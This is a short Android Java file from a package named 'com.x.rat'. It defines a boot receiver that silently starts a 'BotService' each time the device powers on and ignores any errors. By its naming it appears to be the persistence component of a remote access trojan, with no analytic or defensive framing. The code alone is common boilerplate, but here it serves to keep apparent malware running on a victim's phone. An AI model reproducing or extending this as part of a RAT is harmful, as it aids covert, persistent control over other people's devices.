package com.x.rat;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;

public class BootReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context c, Intent i) {
        Intent svc = new Intent(c, BotService.class);
        try {
            if (Build.VERSION.SDK_INT >= 26) {
                c.startForegroundService(svc);
            } else {
                c.startService(svc);
            }
        } catch (Exception ignored) {}
    }
}
